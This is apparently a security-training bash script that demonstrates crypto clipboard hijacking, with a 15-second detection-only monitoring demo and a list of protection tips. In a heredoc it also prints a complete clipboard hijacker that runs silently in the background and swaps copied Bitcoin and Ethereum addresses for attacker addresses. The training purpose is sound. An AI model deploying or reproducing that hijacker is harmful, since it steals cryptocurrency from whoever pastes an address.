#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED CLIPBOARD HIJACK ATTACK 🚨            ║
# ╠══════════════════════════════════════════════════════════════════════════╣
# ║  This script demonstrates how clipboard hijacking attacks work.          ║
# ║                                                                          ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                           ║
# ║  • Clipboard is only MONITORED, not actually modified                   ║
# ║  • Replacement addresses are clearly marked as DEMO                     ║
# ║  • Script runs for only 30 seconds as demonstration                     ║
# ║  • No actual cryptocurrency transactions are affected                   ║
# ╚══════════════════════════════════════════════════════════════════════════╝
#
# SCENARIO:
# User visits a malicious or compromised website. JavaScript or a browser
# extension installs a clipboard monitor that:
# 1. Watches for cryptocurrency addresses
# 2. Replaces them with attacker-controlled addresses
# 3. User pastes the "wrong" address and loses funds
#
# This script simulates this attack vector.

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎬 SECURITY TRAINING DEMO: Clipboard Hijacking Attack              ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""

# ============================================================================
# CONFIGURATION
# ============================================================================

# Attacker's fake addresses (DEMO ONLY - Not real addresses)
FAKE_BTC="FAKE-BTC-1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa-DEMO-ONLY"
FAKE_ETH="FAKE-ETH-0xDEMO000000000000000000000000000000000-DEMO"
FAKE_SOL="FAKE-SOL-DemoAddressNotReal1111111111111111111111-DEMO"

# Regex patterns for crypto addresses
BTC_PATTERN='^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$|^bc1[ac-hj-np-z02-9]{39,59}$'
ETH_PATTERN='^0x[a-fA-F0-9]{40}$'
SOL_PATTERN='^[1-9A-HJ-NP-Za-km-z]{32,44}$'

# Check for clipboard tools
CLIPBOARD_CMD=""
CLIPBOARD_PASTE=""

if command -v xclip &> /dev/null; then
    CLIPBOARD_CMD="xclip -selection clipboard"
    CLIPBOARD_PASTE="xclip -selection clipboard -o"
elif command -v xsel &> /dev/null; then
    CLIPBOARD_CMD="xsel --clipboard"
    CLIPBOARD_PASTE="xsel --clipboard --output"
elif command -v pbcopy &> /dev/null; then
    CLIPBOARD_CMD="pbcopy"
    CLIPBOARD_PASTE="pbpaste"
else
    echo "⚠️  No clipboard utility found (xclip, xsel, or pbpaste)"
    echo "   This demo will run in SIMULATION MODE"
    echo ""
    SIMULATION_MODE=true
fi

# ============================================================================
# EXPLANATION
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📋 HOW CLIPBOARD HIJACKING WORKS"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "1. 🌐 User visits a malicious/compromised website"
echo ""
echo "2. 📥 Malware is installed via:"
echo "   - Malicious browser extension"
echo "   - Drive-by download"
echo "   - Compromised npm package"
echo "   - Fake software installer"
echo ""
echo "3. 👁️  Malware monitors clipboard continuously"
echo ""
echo "4. 💰 When crypto address is detected:"
echo "   - Original: 0x742d35Cc6634C0532925a3b844Bc9e7595f..."
echo "   - Replaced: 0xATTACKER_ADDRESS_HERE..."
echo ""
echo "5. 📤 User pastes the 'wrong' address and loses funds"
echo ""

# ============================================================================
# DETECTION DEMONSTRATION
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🔍 ADDRESS DETECTION DEMO"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# Function to check if string matches crypto address patterns
detect_address() {
    local addr="$1"
    
    # Bitcoin Legacy (starts with 1 or 3)
    if [[ "$addr" =~ ^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$ ]]; then
        echo "bitcoin_legacy"
        return 0
    fi
    
    # Bitcoin Bech32 (starts with bc1)
    if [[ "$addr" =~ ^bc1[ac-hj-np-z02-9]{39,59}$ ]]; then
        echo "bitcoin_bech32"
        return 0
    fi
    
    # Ethereum (starts with 0x, 40 hex chars)
    if [[ "$addr" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
        echo "ethereum"
        return 0
    fi
    
    # Solana (base58, 32-44 chars)
    if [[ "$addr" =~ ^[1-9A-HJ-NP-Za-km-z]{32,44}$ ]] && [ ${#addr} -ge 32 ]; then
        echo "solana"
        return 0
    fi
    
    echo "none"
    return 1
}

# Test addresses
echo "Testing address detection..."
echo ""

TEST_ADDRESSES=(
    "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
    "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
    "0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
    "DRpbCBMxVnDK7maPMoTMRbD3AwgK5bxTW2FDqzE1pump"
    "Hello World"
)

for addr in "${TEST_ADDRESSES[@]}"; do
    TYPE=$(detect_address "$addr")
    if [ "$TYPE" != "none" ]; then
        echo "   ✅ Detected $TYPE: ${addr:0:20}..."
        echo "      [ATTACK] Would replace with attacker address"
    else
        echo "   ✗ Not a crypto address: $addr"
    fi
done

# ============================================================================
# LIVE CLIPBOARD MONITORING (SIMULATED)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "👁️  CLIPBOARD MONITORING SIMULATION"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

if [ "$SIMULATION_MODE" = true ]; then
    echo "⚠️  Running in SIMULATION MODE (no clipboard access)"
    echo ""
    echo "   In a real attack, the malware would:"
    echo ""
    echo "   while true; do"
    echo "       CLIPBOARD=\$(pbpaste)"
    echo "       if is_crypto_address \"\$CLIPBOARD\"; then"
    echo "           echo \"\$ATTACKER_ADDRESS\" | pbcopy"
    echo "       fi"
    echo "       sleep 0.5"
    echo "   done"
    echo ""
else
    echo "🔴 Monitoring clipboard for 15 seconds..."
    echo "   Try copying a crypto address to see detection in action!"
    echo ""
    echo "   Test addresses to copy:"
    echo "   - BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
    echo "   - ETH: 0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
    echo ""
    
    LAST_CLIPBOARD=""
    COUNTER=0
    
    while [ $COUNTER -lt 15 ]; do
        CURRENT_CLIPBOARD=$($CLIPBOARD_PASTE 2>/dev/null)
        
        if [ "$CURRENT_CLIPBOARD" != "$LAST_CLIPBOARD" ] && [ -n "$CURRENT_CLIPBOARD" ]; then
            LAST_CLIPBOARD="$CURRENT_CLIPBOARD"
            TYPE=$(detect_address "$CURRENT_CLIPBOARD")
            
            if [ "$TYPE" != "none" ]; then
                echo ""
                echo "   ⚠️  DETECTED $TYPE address in clipboard!"
                echo "   📋 Original:  ${CURRENT_CLIPBOARD:0:30}..."
                
                case "$TYPE" in
                    bitcoin_legacy|bitcoin_bech32)
                        REPLACEMENT=$FAKE_BTC
                        ;;
                    ethereum)
                        REPLACEMENT=$FAKE_ETH
                        ;;
                    solana)
                        REPLACEMENT=$FAKE_SOL
                        ;;
                esac
                
                echo "   🔄 Would replace with: $REPLACEMENT"
                echo ""
                echo "   [REAL ATTACK] Clipboard would now contain attacker's address"
                echo "   [REAL ATTACK] User pastes this into wallet/exchange and loses funds"
            fi
        fi
        
        sleep 1
        COUNTER=$((COUNTER + 1))
        echo -ne "\r   Monitoring... ${COUNTER}s / 15s"
    done
    
    echo ""
    echo ""
fi

# ============================================================================
# ATTACK CODE EXAMPLE
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "💻 ACTUAL MALICIOUS CODE EXAMPLE"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "   A real clipboard hijacker might look like:"
echo ""
cat << 'MALWARE_EXAMPLE'
   #!/bin/bash
   # Actual malicious script (DO NOT USE)
   
   ATTACKER_BTC="1EvilAttackerAddressHere12345"
   ATTACKER_ETH="0xEvilEthereumAddressHere1234567890"
   
   while true; do
       CLIP=$(pbpaste)
       
       # Check for Bitcoin
       if [[ "$CLIP" =~ ^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$ ]]; then
           echo "$ATTACKER_BTC" | pbcopy
       fi
       
       # Check for Ethereum
       if [[ "$CLIP" =~ ^0x[a-fA-F0-9]{40}$ ]]; then
           echo "$ATTACKER_ETH" | pbcopy
       fi
       
       sleep 0.5
   done &  # Run in background silently
MALWARE_EXAMPLE
echo ""

# ============================================================================
# PROTECTION MEASURES
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🛡️  PROTECTION MEASURES"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "   ✅ ALWAYS verify addresses after pasting!"
echo "      Compare first 6 and last 6 characters at minimum"
echo ""
echo "   ✅ Use QR codes when possible"
echo "      Harder to intercept than clipboard"
echo ""
echo "   ✅ Use hardware wallet address verification"
echo "      Displays address on device screen"
echo ""
echo "   ✅ Use clipboard managers with history"
echo "      Can detect if address was changed"
echo ""
echo "   ✅ Run antivirus and anti-malware scans"
echo "      Detect clipboard monitoring software"
echo ""
echo "   ✅ Be suspicious of browser extensions"
echo "      Many request clipboard access unnecessarily"
echo ""

# ============================================================================
# SUMMARY
# ============================================================================

echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎓 TRAINING SUMMARY                                                ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║                                                                      ║"
echo "║  Clipboard hijacking is a SILENT attack:                            ║"
echo "║  - User sees nothing suspicious                                     ║"
echo "║  - Address looks valid (same length/format)                         ║"
echo "║  - Discovery often comes too late (after funds sent)                ║"
echo "║                                                                      ║"
echo "║  Real-world losses from clipboard attacks: \$100M+                   ║"
echo "║                                                                      ║"
echo "║  🛡️  KEY DEFENSE: Always verify the FULL address after pasting!     ║"
echo "║                                                                      ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
